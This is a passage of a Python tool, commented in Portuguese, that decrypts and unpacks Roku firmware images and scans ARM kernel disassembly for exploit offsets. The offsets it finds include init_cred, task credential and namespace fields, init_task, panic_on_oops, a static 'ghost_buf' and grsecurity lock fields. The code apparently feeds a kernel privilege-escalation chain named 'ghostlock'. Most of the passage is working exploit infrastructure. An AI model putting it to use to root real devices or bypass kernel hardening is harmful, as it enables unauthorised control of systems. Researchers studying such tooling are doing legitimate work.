                raise ValueError("candidatos task_nsproxy=%s" % sorted(cand))
            task_ns = cand.pop()
            offsets["task_nsproxy"] = task_ns
            evidence["task_nsproxy"] = "switch_task_namespaces: ldr/str de nsproxy em task+0x%x" % task_ns
        except Exception as e:
            mark_todo("task_nsproxy", e, "load/store em switch_task_namespaces")

        # ghostlock v2: init_task (refs de init_cred em real_cred/cred) + init_fs/init_nsproxy
        try:
            ic = offsets.get("init_cred")
            trc = offsets.get("task_real_cred")
            tc = offsets.get("task_cred")
            if not (isinstance(ic, int) and isinstance(trc, int) and isinstance(tc, int)):
                raise ValueError("init_cred/task_real_cred/task_cred ausentes")
            cands = {}
            for off in self.ptr_hits(ic):
                va = self.base + off
                for key, disp in (("task_real_cred", trc), ("task_cred", tc)):
                    b = va - disp
                    if b >= self.base and b < 0xfff00000 and (b & 3) == 0:
                        cands.setdefault(b, set()).add(key)
            good = []
            tfs = offsets.get("task_fs")
            tns = offsets.get("task_nsproxy")
            for b, keys in sorted(cands.items()):
                if keys != {"task_real_cred", "task_cred"}:
                    continue
                fs = ns = None
                for key, out in (("task_fs", "fs"), ("task_nsproxy", "ns")):
                    off = offsets.get(key)
                    if isinstance(off, int):
                        o = self.va_off(b + off)
                        if 0 <= o <= len(self.raw) - 4:
                            v = self.u32(o)
                            if key == "task_fs":
                                fs = v
                            else:
                                ns = v
                if isinstance(fs, int) and self.base <= fs < 0xfff00000 and isinstance(ns, int) and self.base <= ns < 0xfff00000:
                    good.append((b, fs, ns))
            if len(good) != 1:
                raise ValueError("candidatos init_task=%s" % [hex(x[0]) for x in good])
            it, fs, ns = good[0]
            offsets["init_task"] = it
            offsets["init_fs"] = fs
            offsets["init_nsproxy"] = ns
            evidence["init_task"] = (
                "init_task derivado dos ponteiros para init_cred(0x%x) em task+0x%x e task+0x%x: 0x%x" % (
                    ic, trc, tc, it))
            evidence["init_fs"] = "init_task(0x%x)+task_fs(0x%x) = 0x%x" % (it, tfs, fs)
            evidence["init_nsproxy"] = "init_task(0x%x)+task_nsproxy(0x%x) = 0x%x" % (it, tns, ns)
        except Exception as e:
            mark_todo("init_task", e, "refs de init_cred em task_real_cred/task_cred")
            mark_todo("init_fs", e, "init_task+task_fs")
            mark_todo("init_nsproxy", e, "init_task+task_nsproxy")

        # ghost_buf: buffer estatico de 20 bytes zerado/copiado por write_CMA_threshold_proc
        try:
            if "write_CMA_threshold_proc" not in self.syms:
                raise ValueError("simbolo write_CMA_threshold_proc ausente")
            memzero = self.syms.get("__memzero") or self.syms.get("memset")
            insns = self.disasm("write_CMA_threshold_proc", 0x400)
            gb = None
            for i, ins in enumerate(insns):
                if not (ins.mnemonic.startswith("bl") and memzero and self.branch_targets(ins) == memzero):
                    continue
                for j in range(i - 1, max(-1, i - 14), -1):
                    y = insns[j]
                    if not y.mnemonic.startswith("mov") or not y.op_str.replace(" ", "").startswith("r0,"):
                        continue
                    reg = y.op_str.split(",", 1)[1].strip()
                    if not reg.startswith("r") or reg == "r0":
                        break
                    for k in range(j - 1, max(-1, j - 14), -1):
                        x = insns[k]
                        l = self.lit(x)
                        if l and self.base <= l < 0xfff00000:
                            try:
                                if x.mnemonic.startswith("ldr") and x.reg_name(x.operands[0].reg) == reg:
                                    gb = l
                                    break
                            except Exception:
                                pass
                    if gb:
                        break
                if gb:
                    break
            if gb is None:
                raise ValueError("literal do buffer de 20 bytes nao localizado em write_CMA_threshold_proc")
            if gb & 3:
                raise ValueError("ghost_buf desalinhado: 0x%x" % gb)
            offsets["ghost_buf"] = gb
            evidence["ghost_buf"] = (
                "write_CMA_threshold_proc: buffer estatico de 20 bytes (__memzero(...,0x14)) @0x%x" % gb)
        except Exception as e:
            mark_todo("ghost_buf", e, "literal em write_CMA_threshold_proc + __memzero 0x14")

        # panic_on_oops: checagem (ldr literal; ldr [reg]; cbz) apos oops_exit em die()
        try:
            insns = self.disasm("die", 0x400)
            ox = self.syms.get("oops_exit")
            po = None
            for i, ins in enumerate(insns):
                if not (ox and ins.mnemonic.startswith("bl") and self.branch_targets(ins) == ox):
                    continue
                for j in range(i + 1, min(i + 48, len(insns) - 2)):
                    x = insns[j]
                    l = self.lit(x)
                    if not l or not (self.base <= l < 0xfff00000):
                        continue
                    y, z = insns[j + 1], insns[j + 2]
                    if not (y.mnemonic.startswith("ldr") and z.mnemonic.startswith("cbz")):
                        continue
                    try:
                        m = self.mem(y)
                        xd = x.reg_name(x.operands[0].reg)
                        if m and m[1] == 0 and m[0] == xd:
                            po = l
                            break
                    except Exception:
                        pass
                if po:
                    break
            if po is None:
                raise ValueError("variavel de panic_on_oops nao localizada em die")
            offsets["panic_on_oops"] = po
            evidence["panic_on_oops"] = (
                "die(): apos oops_exit, ldr literal 0x%x -> ldr [rX] -> cbz decide panic()" % po)
        except Exception as e:
            mark_todo("panic_on_oops", e, "padrao ldr literal/ldr/cbz em die apos oops_exit")

        # current_chrooted -> cadeia task->nsproxy->mnt_ns->root, fs_root
        try:
            insns = self.disasm("current_chrooted", 0x1a0)
            cti = self.syms.get("current_thread_info")
            ti_reg = None
            idx0 = None
            for idx, ins in enumerate(insns):
                if ins.mnemonic.startswith("bl") and self.branch_targets(ins) == cti:
                    for j in range(idx + 1, min(idx + 14, len(insns))):
                        in2 = insns[j]
                        if in2.mnemonic.startswith("ldr"):
                            for op in in2.operands:
                                if op.type == 3 and op.mem.disp == 0xc and in2.reg_name(op.mem.base) == "r0":
                                    ti_reg = in2.reg_name(in2.operands[0].reg)
                                    idx0 = j
                                    break
                        if ti_reg:
                            break
                if ti_reg:
                    break
            if not ti_reg:
                raise ValueError("task nao localizado em current_chrooted")
            reg = ti_reg
            chain = []
            start = idx0 + 1
            for _ in range(4):
                found = None
                for k in range(start, len(insns)):
                    in2 = insns[k]
                    if in2.mnemonic.startswith("ldr"):
                        m = self.mem(in2)
                        if m and m[0] == reg:
                            dest = in2.reg_name(in2.operands[0].reg)
                            found = (k, dest, m[1])
                            break
                if not found:
                    break
                k, dest, disp = found
                chain.append((disp, dest))
                reg = dest
                start = k + 1
            if len(chain) >= 3 and task_ns is not None and chain[0][0] == task_ns:
                offsets["mnt_namespace_root"] = chain[2][0]
                evidence["mnt_namespace_root"] = (
                    "current_chrooted: task->nsproxy(+0x%x)->mnt_ns(+0x%x)->root(+0x%x)" % (
                        chain[0][0], chain[1][0], chain[2][0]))
            else:
                raise ValueError("cadeia nsproxy/mnt_ns/root inesperada: %s" % chain)
            # fs_root: achar load do task_fs em current_chrooted e o par de loads fs+root/+4
            fsreg = None
            for in2 in insns:
                if in2.mnemonic.startswith("ldr") and task_fs is not None:
                    m = self.mem(in2)
                    if m and m[1] == task_fs:
                        fsreg = in2.reg_name(in2.operands[0].reg)
                        break
            if not fsreg:
                raise ValueError("registrador fs nao localizado em current_chrooted")
            fs_offs = []
            for in2 in insns:
                if in2.mnemonic.startswith("ldr"):
                    m = self.mem(in2)
                    if m and m[0] == fsreg and 0 < m[1] < 0x80:
                        fs_offs.append(m[1])
            pair = [(x, y) for x in fs_offs for y in fs_offs if y == x + 4]
            if not pair:
                raise ValueError("par fs->root nao encontrado: %s" % fs_offs)
            fr = min(pair[0])
            offsets["fs_root"] = fr
            evidence["fs_root"] = "current_chrooted: current->fs lido em task+0x%x; fs->root em fs+0x%x (+dentry em +0x%x)" % (
                task_fs, fr, fr + 4)
        except Exception as e:
            if "mnt_namespace_root" not in offsets:
                mark_todo("mnt_namespace_root", e, "cadeia task->nsproxy->mnt_ns->root em current_chrooted")
            if "fs_root" not in offsets:
                mark_todo("fs_root", e, "par de loads fs->root em current_chrooted")

        # thread_size via current_thread_info
        try:
            insns = self.disasm("current_thread_info", 0x100)
            sh_lsr = set()
            sh_lsl = set()
            for ins in insns:
                m = re.search(r"#(0x[0-9a-f]+|\d+)", ins.op_str)
                if not m:
                    continue
                n = int(m.group(1), 0)
                if 8 <= n <= 16:
                    if ins.mnemonic.startswith("lsr"):
                        sh_lsr.add(n)
                    if ins.mnemonic.startswith("lsl"):
                        sh_lsl.add(n)
            both = sh_lsr & sh_lsl
            if len(both) != 1:
                raise ValueError("shifts current_thread_info=%s/%s" % (sh_lsr, sh_lsl))
            shift = both.pop()
            offsets["thread_size"] = 1 << shift
            evidence["thread_size"] = (
                "current_thread_info mascara stack com lsr/lsl #%d => THREAD_SIZE=0x%x" % (shift, 1 << shift))
        except Exception as e:
            mark_todo("thread_size", e, "shifts lsr/lsl em current_thread_info")

        # page_offset / task_size
        try:
            page_offset = self.base & ~0x0fffffff
            offsets["page_offset"] = page_offset
            evidence["page_offset"] = (
                "base da imagem 0x%x arredondada a 16MiB (ARM PAGE_OFFSET; consiste com _stext 0x%x)" % (
                    self.base, offsets.get("_stext", 0)))
            lits = []
            for ins in self.disasm("arch_get_unmapped_area", 0x300):
                l = self.lit(ins)
                if l and page_offset - 0x08000000 <= l < page_offset:
                    lits.append(l)
            if not lits:
                raise ValueError("literal de TASK_SIZE nao encontrado em arch_get_unmapped_area")
            task_size = collections.Counter(lits).most_common(1)[0][0]
            offsets["task_size"] = task_size
            evidence["task_size"] = (
                "literal %s em arch_get_unmapped_area (limite de endereco user-space; "
                "equivalente a TASK_SIZE deste kernel)" % ("0x%x" % task_size))
        except Exception as e:
            if "page_offset" not in offsets:
                mark_todo("page_offset", e, "base da imagem")
            if "task_size" not in offsets:
                mark_todo("task_size", e, "literal em arch_get_unmapped_area")

        required = ["_stext", "init_cred", "tcp_wmem_data", "__per_cpu_offset", "runqueues",
                    "rb_erase", "current_chrooted", "rq_curr", "rq_idle", "task_fs",
                    "task_nsproxy", "task_real_cred", "task_cred", "fs_root",
                    "mnt_namespace_root", "page_offset", "task_size", "thread_size",
                    "ghost_buf", "init_task", "init_fs", "init_nsproxy", "panic_on_oops"]
        for k in required:
            offsets.setdefault(k, "TODO")

        return {
            "offsets": offsets,
            "superroot": superroot,
            "evidence": evidence,
            "todos": todos,
            "details": {"grsec_entries": details.get("grsec_entries", [])},
        }

    def _looks_like_cred(self, va):
        o = self.va_off(va)
        if o < 0 or o > len(self.raw) - 0x48:
            return False
        usage = self.u32(o)
        if not (0 < usage < 100):
            return False
        if any(self.u32(o + i) != 0 for i in range(4, 0x24, 4)):
            return False
        caps = [self.u32(o + i) for i in range(0x30, 0x48, 4)]
        return caps == [0xffffffff, 0x3f, 0xffffffff, 0x3f, 0xffffffff, 0x3f]


def analyze_raw_kernel(raw, origin="kernel", log=print, base_hint=None, live_syms=None):
    """Analisa um kernel cru ARM (ELF ou raw com kallsyms embutido).

    live_syms: dict name->addr de /proc/kallsyms da TV (fallback se o kallsyms
    embutido nao for extraivel; tambem usado para conferir funcoes no scan MTD).
    """
    if raw[:4] == b"\x7fELF":
        image, base, syms, types, funcs = load_elf32(raw)
        tabmeta = {"source": "ELF .symtab", "symbols": len(syms)}
    else:
        try:
            tab = extract_kallsyms(raw)
            syms = tab["symbols"]
            types = tab["types"]
            funcs = None
            base = tab["relative_base"]
            if base_hint is not None and abs(base - base_hint) > 0x100000:
                base = base_hint
            image = raw
            tabmeta = dict(tab["meta"])
            if live_syms:
                tabmeta["live_syms_available"] = len(live_syms)
                for k, v in live_syms.items():
                    if k not in syms and isinstance(v, int):
                        syms[k] = v
                        types.setdefault(k, "T")
        except Exception as e0:
            if not live_syms:
                raise
            syms = {k: int(v) for k, v in live_syms.items() if isinstance(v, int)}
            types = {k: "T" for k in syms}
            funcs = sorted((a, n) for n, a in syms.items())
            base = base_hint or 0x80008000
            image = raw
            tabmeta = {"source": "/proc/kallsyms (live fallback)", "symbols": len(syms),
                       "embedded_error": str(e0)}
    key = sha256(raw)
    cached = _ANALYSIS_CACHE.get(key)
    if cached is None:
        an = KernelAnalyzer(image, base, syms, types, funcs, log=log)
        res = an.analyze()
        cached = {"analysis": res, "base": base, "kallsyms": tabmeta,
                  "symbols_count": len(syms), "image_size": len(image)}
        _ANALYSIS_CACHE[key] = cached
    return cached


# ---------------------------------------------------------------------------
# deteccao/validacao/extracao de containers (uImage, AImage, tar, squashfs)
# ---------------------------------------------------------------------------
UIMAGE_MAGIC = b"\x27\x05\x19\x56"


def parse_uimage(blob):
    """Valida e descompacta um uImage. Retorna dict ou levanta ValueError."""
    if len(blob) < 64 or blob[:4] != UIMAGE_MAGIC:
        raise ValueError("magic uImage ausente")
    magic, hcrc, dtime, usize, load, ep, dcrc, os_, arch, itype, comp, name = struct.unpack(
        ">IIIIIIIBBBB32s", blob[:64])
    hdr = bytearray(blob[:64])
    hdr[4:8] = b"\0\0\0\0"
    hcrc_calc = zlib.crc32(hdr) & 0xffffffff
    if hcrc_calc != hcrc:
        raise ValueError("uImage header CRC invalido (0x%08x != 0x%08x)" % (hcrc_calc, hcrc))
    if 64 + usize > len(blob):
        raise ValueError("uImage truncado (%d < %d)" % (len(blob), 64 + usize))
    payload = blob[64:64 + usize]
    dcrc_calc = zlib.crc32(payload) & 0xffffffff
    if dcrc_calc != dcrc:
        raise ValueError("uImage data CRC invalido (0x%08x != 0x%08x)" % (dcrc_calc, dcrc))
    comp_name = {0: "none", 1: "gzip", 2: "bzip2", 3: "lzma", 4: "lzo", 5: "lz4"}.get(comp & 0x0f, str(comp))
    raw = None
    if comp in (1, 2) and payload[:2] == b"\x1f\x8b":
        try:
            raw = gzip.decompress(payload)
        except Exception as e:
            raise ValueError("gzip do uImage falhou: %s" % e)
    elif comp == 2 and payload[:2] == b"BZ":
        try:
            import bz2
            raw = bz2.decompress(payload)
        except Exception as e:
            raise ValueError("bzip2 do uImage falhou: %s" % e)
    elif comp == 3 or payload[:1] == b"\x5d" or payload[:6] == b"\xfd7zXZ\x00":
        try:
            if payload[:6] == b"\xfd7zXZ\x00":
                raw = lzma.decompress(payload)
            else:
                raw = lzma.LZMADecompressor(format=lzma.FORMAT_ALONE).decompress(payload)
        except Exception as e:
            try:
                raw = lzma.decompress(payload)
            except Exception as e2:
                raise ValueError("lzma/xz do uImage falhou: %s / %s" % (e, e2))
    elif comp == 0:
        raw = payload
    else:
        raise ValueError("compressao uImage nao suportada: %s" % comp_name)
    return {
        "header_crc": "0x%08x" % hcrc, "header_crc_valid": True,
        "data_crc": "0x%08x" % dcrc, "data_crc_valid": True,
        "compression": comp_name, "size": usize, "load": "0x%08x" % load,
        "entry": "0x%08x" % ep, "os": os_, "arch": arch, "type": itype,
        "name": name.split(b"\0")[0].decode("latin-1", "replace"),
        "date_ts": dtime, "date_utc": utc_from_ts(dtime),
        "compressed_sha256": sha256(payload), "raw_kernel": raw,
    }


def detect_kernel_version(raw):
    info = {}
    m = re.search(rb"Linux version ([0-9][^\s]*) \(([^)]*)\) \(gcc version ([^)]*)\) ([^\x00\n]*)", raw)
    if m:
        info["version"] = m.group(1).decode("latin-1", "replace")
        info["compiler_user"] = m.group(2).decode("latin-1", "replace")
        info["gcc"] = m.group(3).decode("latin-1", "replace")
        info["build_line"] = m.group(4).decode("latin-1", "replace")
        info["linux_version"] = m.group(0).decode("latin-1", "replace")
    m2 = re.search(rb"([0-9]+\.[0-9]+\.[0-9]+[^\x00\n]*?) (SMP[^\x00\n]*)", raw)
    if m2 and "build_line" not in info:
        info["build_line"] = m2.group(0).decode("latin-1", "replace")
    # build-info tipo DDG.04E05537A_@20251007_20:18 ou DDG.14E38300A
    bids = sorted(set(m.group(0).decode("latin-1", "replace") for m in
                      re.finditer(rb"[A-Z]{3}\.[0-9A-F]{8,}[A-Z]", raw)))
    if bids:
        info["build_ids"] = bids[:10]
    b = re.search(rb"(DDG\.[0-9A-F]{8,}[A-Z])_@([0-9]{8})_([0-9]{2}:[0-9]{2})", raw)
    if b:
        info["build_info"] = {
            "id": b.group(1).decode(), "date": b.group(2).decode(),
            "time": b.group(3).decode(),
        }
    dates = sorted(set(m.group(0).decode() for m in re.finditer(rb"20[0-9]{6}", raw)))
    if dates:
        info["date_strings"] = dates[:10]
    return info


def _metadata_from_aimage_or_blob(data):
    """Procura build-info embutido no AImage/membro (ex.: DDG.14E38300A + data/hora)."""
    out = {}
    ids = sorted(set(m.group(0).decode() for m in re.finditer(rb"DDG\.[0-9A-F]{8,}[A-Z]", data)))
    if ids:
        out["build_ids"] = ids
        m = re.search(rb"DDG\.([0-9A-F]{8,}[A-Z])", data)
        if m:
            win = data[max(0, m.start() - 32):m.end() + 512]
            d = re.search(rb"20[0-9]{6}", win)
            t = re.search(rb"(?<![0-9])[0-2][0-9]:[0-5][0-9](?![0-9])", win)
            bi = {"id": m.group(0).decode()}
            if d:
                bi["date"] = d.group(0).decode()
            if t:
                bi["time"] = t.group(0).decode()
            out["build_info"] = bi
    return out


def parse_aimage(data, source="aimage", role=None, context=None, log=print, live_syms=None):
    """Parseia container Roku AImage (imgARMcCprod) e processa secoes de kernel."""
    report = {"source": source, "format": "Roku AImage (imgARMcCprod)", "sections": [],
              "kernels": [], "warnings": [], "metadata": {}}
    report["metadata"].update(_metadata_from_aimage_or_blob(data))
    off = 0
    idx = 0
    while off + 256 <= len(data):
        if data[off + 8:off + 16] != b"imgARMcC":
            break
        f = struct.unpack_from("<15I", data, off)
        release, platform, kind, length, dlen, start, link, entry, flags, ts, host = f[4:]
        sec = {
            "index": idx, "offset": "0x%x" % off, "kind": "0x%x" % kind,
            "type": AIMAGE_TYPES.get(kind, "unknown"), "length": "0x%x" % length,
            "data_length": "0x%x" % dlen, "start": "0x%x" % start,
            "link": "0x%x" % link, "entry": "0x%x" % entry, "flags": "0x%x" % flags,
            "encryption_field": (flags >> 6) & 7,
            "timestamp": ts, "time_utc": utc_from_ts(ts),
            "release_id": "0x%x" % release, "platform_id": "0x%x" % platform,
        }
        if length < 256 or off + length > len(data) or start < 0 or start >= length:
            report["warnings"].append("secao AImage invalida em offset 0x%x (len=0x%x start=0x%x)" % (off, length, start))
            break
        payload = data[off + start:off + length]
        sec["payload_size"] = len(payload)
        sec["payload_sha256"] = sha256(payload)
        sec["payload_md5"] = md5(payload)
        report["sections"].append(sec)
        if kind == 24 or payload[:4] == UIMAGE_MAGIC:
            try:
                ui = parse_uimage(payload)
                raw = ui.pop("raw_kernel")
                sec["uimage"] = ui
                verdict = analyze_kernel_blob(raw, origin="%s section%d kind=0x18" % (source, idx),
                                              role=role, container="Roku AImage/uImage", log=log,
                                              live_syms=live_syms)
                verdict["aimage_metadata"] = report.get("metadata", {})
                report["kernels"].append(verdict)
            except Exception as e:
                report["warnings"].append("secao %d kind=0x%x candidata a kernel rejeitada: %s" % (idx, kind, e))
                sec["kernel_error"] = str(e)
        off += length
        idx += 1
    report["parsed_end"] = "0x%x" % off
    report["remaining_bytes"] = len(data) - off
    return report


def analyze_kernel_blob(raw, origin="kernel", role=None, container="raw",
                        uimage_info=None, log=print, live_syms=None, base_hint=None):
    """Analisa bytes de kernel cru (vmlinux) e retorna dicionario de candidato/report."""
    key = sha256(raw)
    cached = _ANALYSIS_CACHE.get(key)
    try:
        if cached is None or (live_syms and not cached.get("live_checked")):
            an = analyze_raw_kernel(raw, origin=origin, log=log, base_hint=base_hint,
                                    live_syms=live_syms)
            an["live_checked"] = bool(live_syms)
            cached = an
        verdict = {
            "origin": origin, "container": container, "role": role,
            "raw_kernel_size": len(raw), "raw_kernel_sha256": key,
            "raw_kernel_md5": md5(raw),
            "kernel_info": detect_kernel_version(raw),
        }
        if uimage_info:
            verdict["uimage"] = uimage_info
        verdict["base"] = "0x%x" % cached["base"]
        verdict["kallsyms"] = cached["kallsyms"]
        verdict["symbols_count"] = cached["symbols_count"]
        verdict["analysis"] = cached["analysis"]
        if live_syms:
            offs = cached["analysis"].get("offsets", {})
            chk = {"matches": [], "mismatches": [], "checked": []}
            for k in ("_stext", "rb_erase", "current_chrooted"):
                if k in live_syms and isinstance(offs.get(k), int):
                    chk["checked"].append(k)
                    if offs[k] == live_syms[k]:
                        chk["matches"].append(k)
                    else:
                        chk["mismatches"].append({"field": k, "image": "0x%x" % offs[k],
                                                  "live": "0x%x" % live_syms[k]})
            verdict["live_kallsyms_check"] = chk
        return verdict
    except Exception as e:
        errv = {
            "origin": origin, "container": container, "role": role,
            "raw_kernel_size": len(raw), "raw_kernel_sha256": key,
            "raw_kernel_md5": md5(raw),
            "kernel_info": detect_kernel_version(raw),
            "error": "analise de simbolos/offsets falhou: %s" % e,
            "analysis": {"offsets": {}, "superroot": {"grsec_block": "TODO", "grsec_lock": "TODO",
                                                      "flags": {}}, "evidence": {},
                         "todos": [{"field": "*", "why": str(e)}]},
        }
        if uimage_info:
            errv["uimage"] = uimage_info
        return errv


def analyze_blob_recursive(data, origin="blob", role=None, context=None, log=print, depth=0, live_syms=None):
    """Detecta e processa ELF/uImage/gzip/xz/AImage/squashfs em um blob."""
    if depth > 3:
        return {"source": origin, "format": "limite de recursao", "kernels": [], "warnings": []}
    if len(data) >= 16 and data[8:16] == b"imgARMcC":
        return parse_aimage(data, source=origin, role=role, log=log, live_syms=live_syms)
    if data[:4] == UIMAGE_MAGIC:
        rep = {"source": origin, "format": "uImage", "sections": [], "kernels": [], "warnings": []}
        try:
            ui = parse_uimage(data)
            raw = ui.pop("raw_kernel")
            v = analyze_kernel_blob(raw, origin=origin, role=role, container="uImage",
                                    uimage_info=ui, log=log)
            rep["kernels"].append(v)
        except Exception as e:
            rep["warnings"].append("uImage rejeitado: %s" % e)
        return rep
    if data[:4] == b"\x7fELF":
        v = analyze_kernel_blob(data, origin=origin, role=role, container="ELF", log=log)
        return {"source": origin, "format": "ELF", "sections": [], "kernels": [v], "warnings": []}
    if data[:2] == b"\x1f\x8b":
        try:
            raw = gzip.decompress(data)
            if b"Linux version" in raw or raw[8:16] in (b"", b"") or True:
                v = analyze_kernel_blob(raw, origin=origin, role=role, container="gzip", log=log)
                return {"source": origin, "format": "gzip", "sections": [], "kernels": [v], "warnings": []}
        except Exception as e:
            return {"source": origin, "format": "gzip", "sections": [], "kernels": [],
                    "warnings": ["gzip falhou: %s" % e]}
    if data[:6] == b"\xfd7zXZ\x00" or data[:1] == b"\x5d":
        try:
            raw = lzma.decompress(data)
            v = analyze_kernel_blob(raw, origin=origin, role=role, container="lzma/xz", log=log)
            return {"source": origin, "format": "lzma/xz", "sections": [], "kernels": [v], "warnings": []}
        except Exception as e:
            return {"source": origin, "format": "lzma/xz", "sections": [], "kernels": [],
                    "warnings": ["lzma/xz falhou: %s" % e]}
    if data[:4] == b"hsqs":
        rep = {"source": origin, "format": "squashfs", "sections": [], "kernels": [], "warnings": []}
        tmp = tempfile.mkdtemp(prefix="miragem-sqfs-")
        try:
            if shutil_which("unsquashfs"):
                sq = os.path.join(tmp, "img.squashfs")
                open(sq, "wb").write(data)
                dst = os.path.join(tmp, "root")
                p = subprocess.run(["unsquashfs", "-q", "-d", dst, sq], capture_output=True, text=True, timeout=180)
                rep["steps"] = ["unsquashfs rc=%d" % p.returncode]
                if p.returncode == 0:
                    for root, _, files in os.walk(dst):
                        for fn in files:
                            if re.search(r"(uImage|zImage|vmlinux|Image|kernel|build-info|BUILD_PLID)", fn, re.I):
                                fp = os.path.join(root, fn)
                                sub = open(fp, "rb").read()
                                if len(sub) < 128 * 1024 * 1024:
                                    ch = analyze_blob_recursive(sub, origin=fp, role=role, log=log, depth=depth + 1)
                                    rep["kernels"].extend(ch.get("kernels", []))
                                    rep["warnings"].extend(ch.get("warnings", []))
            else:
                rep["warnings"].append("unsquashfs ausente")
        except Exception as e:
            rep["warnings"].append("squashfs: %s" % e)
        finally:
            shutil.rmtree(tmp, ignore_errors=True)
        return rep
    if data[:4] == b"UBI#":
        return {"source": origin, "format": "UBI", "sections": [], "kernels": [],
                "warnings": ["UBI detectado; extraia/analise as imagens (ubidump/ubireader) e passe --kernel"]}
    # candidato a kernel cru (ARM Linux): precisa ter kallsyms ou Linux version
    if data[:4] == b"\x01\x90\x8f\xe2" or (b"Linux version" in data and len(data) > 2 * 1024 * 1024):
        v = analyze_kernel_blob(data, origin=origin, role=role, container="raw", log=log)
        return {"source": origin, "format": "raw kernel", "sections": [], "kernels": [v], "warnings": []}
    # fallback: procurar uImage com CRC valido dentro do blob/dump (ex.: particao MTD)
    return scan_blob_for_uimages(data, origin=origin, role=role, log=log)


def scan_blob_for_uimages(data, origin="blob", role=None, log=print, max_candidates=8):
    rep = {"source": origin, "format": "raw blob/particao", "sections": [], "kernels": [],
           "warnings": [], "uimage_scan": {"magic_hits": 0, "crc_valid": 0, "rejected": []}}
    hits = []
    i = 0
    while True:
        i = data.find(UIMAGE_MAGIC, i)
        if i < 0:
            break
        hits.append(i)
        if len(hits) >= 128:
            break
        i += 1
    rep["uimage_scan"]["magic_hits"] = len(hits)
    seen = set()
    for off in hits:
        try:
            if off + 64 > len(data):
                continue
            blob = data[off:]
            hdr = blob[:64]
            fields = struct.unpack(">IIIIIIIBBBB32s", hdr)
            if fields[3] == 0 or fields[3] > len(data):
                raise ValueError("tamanho invalido")
            ui_blob = data[off:off + 64 + fields[3]]
            ui = parse_uimage(ui_blob)
            rep["uimage_scan"]["crc_valid"] += 1
            raw = ui.pop("raw_kernel")
            key = sha256(raw)
            if key in seen:
                continue
            seen.add(key)
            if len(rep["kernels"]) >= max_candidates:
                break
            v = analyze_kernel_blob(raw, origin="%s+0x%x" % (origin, off), role=role,
                                    container="uImage(em blob)", uimage_info=ui, log=log)
            v.setdefault("uimage", {})["offset"] = "0x%x" % off
            rep["kernels"].append(v)
        except Exception as e:
            if len(rep["uimage_scan"]["rejected"]) < 20:
                rep["uimage_scan"]["rejected"].append({"offset": "0x%x" % off, "reason": str(e)})
    if not rep["kernels"]:
        rep["warnings"].append("nenhum uImage valido (CRC32 cabecalho+dados) no blob")
    return rep


def shutil_which(x):
    for d in os.environ.get("PATH", "").split(os.pathsep):
        p = os.path.join(d, x)
        if os.path.isfile(p) and os.access(p, os.X_OK):
            return p
    return None


# ---------------------------------------------------------------------------
# update.roku (AES-128-CBC externo -> TAR -> manifest/AImage/uImage)
# ---------------------------------------------------------------------------
def _looks_like_tar(data):
    return len(data) >= 512 and (data[257:262] == b"ustar" or data[:8] == b"manifest")


def _decrypt_update_to_temp(path, log=print):
    size = os.path.getsize(path)
    if size < 32 or size % 16 != 0:
        raise ValueError("update.roku criptografado deve ter tamanho multiplo de 16 (got %d)" % size)
    fd, tmp = tempfile.mkstemp(prefix="miragem-update-", suffix=".tar")
    os.close(fd)
    t0 = time.time()
    try:
        try:
            from cryptography.hazmat.primitives.ciphers import Cipher, algorithms, modes
            from cryptography.hazmat.backends import default_backend
            dec = Cipher(algorithms.AES(ROKU_UPDATE_AES_KEY), modes.CBC(b"\0" * 16),
                         backend=default_backend()).decryptor()
            with open(path, "rb") as fin, open(tmp, "wb") as fout:
                total = 0
                while True:
                    b = fin.read(1024 * 1024)
                    if not b:
                        break
                    out = dec.update(b)
                    fout.write(out)
                    total += len(out)
                out = dec.finalize()
                fout.write(out)
            # remove PKCS7
            with open(tmp, "r+b") as f:
                f.seek(-16, os.SEEK_END)
                tail = f.read(16)
                pad = tail[-1]
                if not (1 <= pad <= 16) or tail[-pad:] != bytes([pad]) * pad:
                    raise ValueError("padding PKCS7 invalido apos decriptar (chave errada?)")
                f.truncate(size - pad)
        except ImportError:
            if not shutil_which("openssl"):
                raise ValueError("necessita cryptography ou openssl para decriptar update.roku")
            subprocess.run(["openssl", "enc", "-d", "-aes-128-cbc",
                            "-K", ROKU_UPDATE_AES_KEY.hex(), "-iv", "0" * 32,
                            "-in", path, "-out", tmp], check=True)
        log("[update] decriptado %s -> temp (%d B em %.1fs)" % (path, os.path.getsize(tmp), time.time() - t0))
        return tmp
    except Exception:
        try:
            os.unlink(tmp)
        except Exception:
            pass
        raise


def parse_manifest_text(raw):
    info = {}
    text = raw.decode("latin-1", "replace")
    for line in text.splitlines():
        m = re.match(r"^([A-Za-z0-9_/()\-\.]+)=(.*)$", line.replace("\r", ""))
        if m:
            k, v = m.group(1), m.group(2)
            # evita lixo binario apos additional_data
            if k.lower() == "additional_data":
                info[k] = v[:64]
                break
            if all(32 <= ord(c) < 127 or c in "\t" for c in v):
                info[k] = v
    return info


def inspect_tar_update(tar_path, log=print, source_name=None):
    """Analisa TAR de update (membro manifest + AImages/main/rescue)."""
    report = {"source": source_name or tar_path, "format": "TAR (update.roku)",
              "manifest": {}, "members": [], "images": [], "kernels": [],
              "warnings": [], "metadata": {}}
    manifest = {}
    members = []
    with tarfile.open(tar_path, "r:") as tf:
        for m in tf:
            if not m.isfile():
                continue
            rec = {"name": m.name, "size": m.size, "tar_offset": m.offset,
                   "tar_data_offset": m.offset_data}
            members.append(rec)
            if m.name == "manifest" or m.size < 4096 and re.search(r"manifest_id=", (tf.extractfile(m).read(4096) or b"").decode("latin-1", "replace")):
                raw = tf.extractfile(m).read() if m.size < 1024 * 64 else b""
                rec["sha256"] = sha256(raw)
                manifest = parse_manifest_text(raw)
                report["manifest"] = manifest
                txt = raw.decode("latin-1", "replace").split("additional_data=", 1)[0]
                report["manifest_text"] = txt.encode("ascii", "replace").decode("ascii")
                continue
            # hash streaming
            fobj = tf.extractfile(m)
            h = hashlib.sha256()
            head = fobj.read(4096)
            h.update(head)
            while True:
                b = fobj.read(1024 * 1024)
                if not b:
                    break
                h.update(b)
            rec["sha256"] = h.hexdigest()
            # decide se vale carregar (AImage/ELF/uImage/gzip/raw pequeno)
            if head[:4] == b"\x7fELF" or head[:4] == UIMAGE_MAGIC or head[:2] == b"\x1f\x8b" or head[8:16] == b"imgARMcC":
                fobj2 = tf.extractfile(m)
                data = fobj2.read()
                if len(data) > 128 * 1024 * 1024:
                    report["warnings"].append("membro %s grande demais (%d B) para carregar" % (m.name, len(data)))
                    continue
                ch = analyze_blob_recursive(data, origin="%s:%s" % (os.path.basename(tar_path), m.name),
                                            role=None, log=log)
                rec["analysis_format"] = ch.get("format")
